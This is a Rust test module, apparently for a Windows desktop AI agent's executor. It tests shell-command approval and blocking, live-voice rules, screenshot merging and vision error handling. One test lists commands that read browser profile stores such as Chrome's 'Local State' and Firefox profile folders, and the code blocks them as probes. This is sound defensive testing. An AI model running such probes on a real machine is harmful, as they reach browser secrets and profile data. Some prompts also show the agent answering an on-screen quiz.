            "Select-String -Path 'C:\\Program Files\\Phi Browser\\resources\\index.js' -Pattern 'tab'",
            "Get-ChildItem 'C:\\Program Files\\Phi Browser\\resources'",
            "Get-ChildItem 'C:\\Program Files\\Google\\Chrome\\Application'",
            "Get-ChildItem 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application'",
            "Get-ChildItem 'C:\\Program Files\\Mozilla Firefox'",
            "Get-ChildItem 'C:\\Program Files\\Zen Browser'",
            "Get-Content \"$env:ProgramFiles\\Phi Browser\\resources\\app.asar\"",
            "dir \"C:/Program Files/Phi Browser/resources\"",
        ];
        for cmd in probes {
            assert!(super::is_browser_install_probe(cmd), "expected probe block: {cmd}");
            let step = crate::logic::router::PlanStep {
                tool: "shell".to_string(),
                args: [("cmd".to_string(), serde_json::json!(cmd))].into_iter().collect(),
            };
            assert!(super::step_needs_approval(&step, "auto").is_none(), "no popup in auto: {cmd}");
            assert!(super::step_needs_approval(&step, "manual").is_none(), "no popup in manual: {cmd}");
        }

        let benign = [
            "Get-ChildItem C:\\Users\\Demo\\Documents",
            "Select-String -Path 'C:\\Users\\Demo\\notes.txt' -Pattern 'chrome'",
            "Get-Process | Where-Object { $_.ProcessName -match 'phi' } | Select-Object Name",
            "sls -Path C:\\Users\\Demo\\app.log -Pattern 'error'",
        ];
        for cmd in benign {
            assert!(!super::is_browser_install_probe(cmd), "false positive: {cmd}");
            assert!(super::is_read_only_shell(cmd), "expected read-only safe: {cmd}");
        }
    }

    #[test]
    fn trigger_emergency_kill_switch_clears_overlay_and_emits_event() {
        let src = include_str!("executor.rs");
        let start = src.find("pub fn trigger_emergency_kill_switch").expect("fn exists");
        let body = &src[start..start + 450];
        assert!(body.contains("svc.guide_overlay.clear();"));
        assert!(body.contains("svc.ui.send(UiEvent::GuideOverlayClear);"));
    }

    #[test]
    fn vision_first_norm1000_image_compaction_and_dive_summary() {
        assert_eq!(
            super::map_norm1000_to_screen_px(500, 250, (0, 0, 1920, 1200)),
            Some((960, 300))
        );
        assert_eq!(
            super::map_norm1000_to_screen_px(0, 1000, (100, 50, 1001, 501)),
            Some((100, 550))
        );
        assert_eq!(
            super::map_norm1000_to_screen_px(-1, 500, (0, 0, 1920, 1200)),
            None
        );
        assert_eq!(
            super::map_norm1000_to_screen_px(1001, 500, (0, 0, 1920, 1200)),
            None
        );

        assert!(super::prompt_targets_current_screen("kerjain kuis ini sampai nomor 15"));
        assert!(super::prompt_targets_current_screen("klik tombol Next page"));
        assert!(!super::prompt_targets_current_screen("berapa 2 + 2?"));

        assert_eq!(super::format_dive_cursor_summary("", true), "Selesai");
        assert_eq!(super::format_dive_cursor_summary("  \n• 15 soal terjawab\nDetail panjang", true), "15 soal terjawab");

        let mut msgs = vec![
            serde_json::json!({
                "role": "user",
                "content": [
                    { "type": "text", "text": "Frame 1" },
                    { "type": "image_url", "image_url": { "url": "data:image/jpeg;base64,AAA" } }
                ]
            }),
            serde_json::json!({
                "role": "user",
                "content": [
                    { "type": "text", "text": "Frame 2" },
                    { "type": "image_url", "image_url": { "url": "data:image/jpeg;base64,BBB" } }
                ]
            }),
        ];
        super::compact_old_image_observations(&mut msgs, 1);
        assert!(msgs[0]["content"].as_str().unwrap().contains("Screenshot lama diringkas"));
        assert!(msgs[1]["content"].is_array());

        // Turn-0 screenshot merges into existing user_msg (zero consecutive user messages)
        let mut umsg = serde_json::json!({ "role": "user", "content": "kerjakan kuis 1-15" });
        super::merge_screen_into_user_msg(&mut umsg, "Layar", "data:image/jpeg;base64,XYZ", 1920, 1200);
        assert!(umsg["content"].is_array());
        assert!(super::messages_contain_image(&[umsg.clone()]));
        assert!(umsg["content"][0]["text"].as_str().unwrap().contains("kerjakan kuis 1-15"));

        // Preserves long user prompt when compacting old Turn-0 screenshot
        let long_prompt = "A".repeat(400);
        let mut umsg_long = serde_json::json!({ "role": "user", "content": long_prompt.clone() });
        super::merge_screen_into_user_msg(&mut umsg_long, "Layar", "data:image/jpeg;base64,111", 1920, 1200);
        let mut pair = vec![umsg_long, msgs[1].clone()];
        super::compact_old_image_observations(&mut pair, 1);
        assert!(pair[0]["content"].as_str().unwrap().contains(&long_prompt));

        // UIA table skipping for Vision-First direct actions & batch
        let mut m_norm = serde_json::Map::new();
        m_norm.insert("action".into(), serde_json::json!("click"));
        m_norm.insert("norm_x".into(), serde_json::json!(500));
        m_norm.insert("norm_y".into(), serde_json::json!(600));
        assert!(!super::action_needs_uia_table(&m_norm));
        let mut m_tgt = serde_json::Map::new();
        m_tgt.insert("action".into(), serde_json::json!("click"));
        m_tgt.insert("target".into(), serde_json::json!("Next page"));
        assert!(!super::action_needs_uia_table(&m_tgt));
        let mut m_elem = serde_json::Map::new();
        m_elem.insert("action".into(), serde_json::json!("click"));
        m_elem.insert("elem_id".into(), serde_json::json!(7));
        assert!(super::action_needs_uia_table(&m_elem));

        // Realtime Live act_element & instant_action normalization
        let mut rt_act = serde_json::Map::new();
        rt_act.insert("id".into(), serde_json::json!(12));
        rt_act.insert("action".into(), serde_json::json!("scroll"));
        rt_act.insert("delta".into(), serde_json::json!(-4));
        let norm_rt = super::normalize_realtime_act_element_args(&rt_act);
        assert_eq!(norm_rt.get("elem_id").and_then(|v| v.as_u64()), Some(12));
        assert_eq!(norm_rt.get("amount").and_then(|v| v.as_u64()), Some(4));
        assert_eq!(norm_rt.get("dir").and_then(|v| v.as_str()), Some("up"));

        assert!(matches!(
            super::parse_realtime_instant_action(&serde_json::json!({"action": "next_tab"})),
            Some(crate::logic::intent::InstantDesktopAction::NextTab)
        ));
        assert!(matches!(
            super::parse_realtime_instant_action(&serde_json::json!({"action": "scroll", "dir": "up", "pages": 2.5})),
            Some(crate::logic::intent::InstantDesktopAction::Scroll { ref dir, pages }) if dir == "up" && (pages - 2.5).abs() < 0.01
        ));

        // Local Live voice screen deictics
        assert!(super::should_attach_turn0_screenshot("apa ini?", false, true));
        assert!(!super::should_attach_turn0_screenshot("berapa 2 + 2?", false, true));
        assert!(super::should_attach_turn0_screenshot("berapa 2 + 2?", true, false));
    }

    #[test]
    fn push_or_merge_user_message_prevents_consecutive_user_roles() {
        // 1) String + String merges cleanly with \n\n
        let mut msgs = vec![
            serde_json::json!({ "role": "system", "content": "sys" }),
            serde_json::json!({ "role": "user", "content": "obs 1" }),
        ];
        super::push_or_merge_user_message(
            &mut msgs,
            serde_json::json!({ "role": "user", "content": "obs 2" }),
        );
        assert_eq!(msgs.len(), 2);
        assert_eq!(msgs[1]["content"].as_str(), Some("obs 1\n\nobs 2"));

        // 2) String (non-native text_observations) + Array (screen_msg) merges into single multipart user
        super::push_or_merge_user_message(
            &mut msgs,
            serde_json::json!({
                "role": "user",
                "content": [
                    { "type": "text", "text": "Screenshot terbaru" },
                    { "type": "image_url", "image_url": { "url": "data:image/jpeg;base64,AAA" } }
                ]
            }),
        );
        assert_eq!(msgs.len(), 2);
        let parts = msgs[1]["content"].as_array().expect("merged array");
        assert_eq!(parts.len(), 3);
        assert_eq!(parts[0]["text"].as_str(), Some("obs 1\n\nobs 2"));
        assert_eq!(parts[1]["text"].as_str(), Some("Screenshot terbaru"));
        assert_eq!(parts[2]["type"].as_str(), Some("image_url"));

        // 3) Array (screen_msg) + String (post-loop synthesis prompt) merges into single user message
        super::push_or_merge_user_message(
            &mut msgs,
            serde_json::json!({ "role": "user", "content": "Langkah eksekusi selesai." }),
        );
        assert_eq!(msgs.len(), 2);
        let parts = msgs[1]["content"].as_array().expect("merged array");
        assert_eq!(parts.len(), 4);
        assert_eq!(parts[3]["text"].as_str(), Some("Langkah eksekusi selesai."));

        // 4) Compacting old images preserves all merged text parts
        super::compact_old_image_observations(&mut msgs, 0);
        let compacted = msgs[1]["content"].as_str().expect("compacted string");
        assert!(compacted.contains("obs 1"));
        assert!(compacted.contains("Langkah eksekusi selesai."));

        // 5) Non-user last message pushes a new user message normally
        msgs.push(serde_json::json!({ "role": "assistant", "content": "ok" }));
        super::push_or_merge_user_message(
            &mut msgs,
            serde_json::json!({ "role": "user", "content": "next turn" }),
        );
        assert_eq!(msgs.len(), 4);
        assert_eq!(msgs[3]["role"].as_str(), Some("user"));
        assert_eq!(msgs[3]["content"].as_str(), Some("next turn"));

        // 6) Array + Array concatenates cleanly
        let mut arr_msgs = vec![serde_json::json!({
            "role": "user",
            "content": [{ "type": "text", "text": "a" }]
        })];
        super::push_or_merge_user_message(
            &mut arr_msgs,
            serde_json::json!({
                "role": "user",
                "content": [{ "type": "text", "text": "b" }]
            }),
        );
        assert_eq!(arr_msgs.len(), 1);
        assert_eq!(arr_msgs[0]["content"].as_array().unwrap().len(), 2);
    }

    #[test]
    fn classify_vision_turn_error_avoids_overly_eager_permanent_disable() {
        use super::VisionErrorDisposition as D;

        // Without images attached, never classify as image-related
        assert_eq!(
            super::classify_vision_turn_error("HTTP 400: model does not support image_url", false),
            D::NotImageRelated
        );

        // Explicit image/vision/multimodal/media errors
        assert_eq!(
            super::classify_vision_turn_error("OpenAI (HTTP 400: model does not support image_url)", true),
            D::ExplicitImageRejection
        );
        assert_eq!(
            super::classify_vision_turn_error("Groq (HTTP 422: multimodal input not supported)", true),
            D::ExplicitImageRejection
        );
        assert_eq!(
            super::classify_vision_turn_error("Router (HTTP 400: unsupported media type)", true),
            D::ExplicitImageRejection
        );
        assert_eq!(
            super::classify_vision_turn_error("Router (HTTP 400: messages[1].content expected string, got array)", true),
            D::ExplicitImageRejection
        );

        // Generic HTTP 400/422 or unrelated content policy must probe-retry instead of blindly blinding vision
        assert_eq!(
            super::classify_vision_turn_error("OpenRouter (HTTP 400: invalid tool_call_id)", true),
            D::ProbeRetryWithoutImages
        );
        assert_eq!(
            super::classify_vision_turn_error("Provider (HTTP 422: content policy filter triggered)", true),
            D::ProbeRetryWithoutImages
        );

        // Server/network/rate-limit errors must not strip images at all
        assert_eq!(
            super::classify_vision_turn_error("OpenAI (HTTP 502: bad gateway)", true),
            D::NotImageRelated
        );
        assert_eq!(
            super::classify_vision_turn_error("Timeout waiting for response", true),
            D::NotImageRelated
        );
    }

    #[test]
    fn synthetic_input_helpers_stamp_selabar_tag() {
        let src = include_str!("executor.rs");
        let prod = &src[..src.find("#[cfg(test)]").unwrap_or(src.len())];
        assert!(
            !prod.contains("dwExtraInfo: 0"),
            "all SendInput sites in executor.rs must stamp SELABAR_SYNTHETIC_INPUT_TAG"
        );
        let sys_src = include_str!("../backend/system.rs");
        let sys_prod = &sys_src[..sys_src.find("#[cfg(test)]").unwrap_or(sys_src.len())];
        assert!(
            !sys_prod.contains("dwExtraInfo: 0"),
            "all SendInput sites in system.rs must stamp SELABAR_SYNTHETIC_INPUT_TAG"
        );
    }

    #[test]
    fn blocks_chrome_profile_env_probes_and_minimizes_powershell_in_live_mode() {
        let profile_probes = [
            "Get-Content \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State\"",
            "Get-Content \"$env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State\" | ConvertFrom-Json",
            "Get-ChildItem \"$env:LOCALAPPDATA\\Google\"",
            "Get-ChildItem \"$env:LOCALAPPDATA\\Microsoft\\Edge\\User Data\"",
            "Get-Content 'C:\\Users\\Asus\\AppData\\Local\\Google\\Chrome\\User Data\\Local State'",
            "Get-ChildItem 'C:\\Users\\Asus\\AppData\\Roaming\\Mozilla\\Firefox\\Profiles'",
            "Start-Process chrome.exe '--profile-directory=Profile 3'",
        ];
        for cmd in profile_probes {
            assert!(
                super::is_browser_install_probe(cmd),
                "expected Chrome/browser profile probe block: {cmd}"
            );
            let step = crate::logic::router::PlanStep {
                tool: "shell".to_string(),
                args: [("cmd".to_string(), serde_json::json!(cmd))].into_iter().collect(),
            };
            assert!(
                super::step_needs_approval(&step, "auto").is_none(),
                "browser profile probe must never pop approval card: {cmd}"
            );
            assert!(super::should_block_shell_in_live_voice(true, "pilih profile zacky", cmd).is_some());
            assert!(super::should_block_shell_in_live_voice(false, "pilih profile zacky", cmd).is_some());
        }

        // In Live Voice mode, UI commands (including clicking Download/Install, opening Download tab,
        // or mentioning "desktop" in a non-folder context) MUST still block PowerShell!
        assert!(super::should_block_shell_in_live_voice(true, "pilih profile zacky", "Get-Process").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "Select Chrome Profile 'zacky'", "Get-Process").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "klik video paling atas", "Get-ChildItem").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "buka chrome profil kedua", "dir C:\\").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "klik tombol download", "Invoke-WebRequest https://example.com").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "klik download di kanan atas", "Invoke-WebRequest https://example.com").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "klik install", "winget list").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "buka tab download di chrome", "Get-ChildItem").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "tutup jendela di desktop", "Stop-Process").is_some());
        assert!(super::should_block_shell_in_live_voice(true, "restart browser", "Stop-Process").is_some());

        // In Live Voice mode, explicit folder/download/install/terminal tasks STILL allow benign PowerShell
        assert!(super::should_block_shell_in_live_voice(true, "cari folder project di D:\\", "Get-ChildItem D:\\").is_none());
        assert!(super::should_block_shell_in_live_voice(true, "tolong download file itu ke downloads", "Invoke-WebRequest https://example.com").is_none());
        assert!(super::should_block_shell_in_live_voice(true, "install ffmpeg pakai winget", "winget install Gyan.FFmpeg").is_none());
        assert!(super::should_block_shell_in_live_voice(true, "cek git status di terminal", "git status").is_none());
        assert!(super::should_block_shell_in_live_voice(true, "find folder projects", "Get-ChildItem").is_none());

        // Outside Live Voice mode, normal non-probe shell commands are not blocked by live rule
        assert!(super::should_block_shell_in_live_voice(false, "cek proses", "Get-Process").is_none());

        // Turn-0 screenshot attaches for both Indonesian AND English Hybrid Gemini Live tasks!
        assert!(super::should_attach_turn0_screenshot("pilih profile zacky", false, true));
        assert!(super::should_attach_turn0_screenshot("Select Chrome Profile 'zacky'", false, true));
        assert!(super::should_attach_turn0_screenshot("Select Zacky", false, true));
        assert!(super::should_attach_turn0_screenshot("Switch to user Zacky", false, true));
        assert!(super::should_attach_turn0_screenshot("masuk ke akun muhammad zacky", false, true));
        assert!(super::should_attach_turn0_screenshot("ganti profil chrome", false, true));
        assert!(!super::should_attach_turn0_screenshot("berapa 2 + 2?", false, true));
    }
}
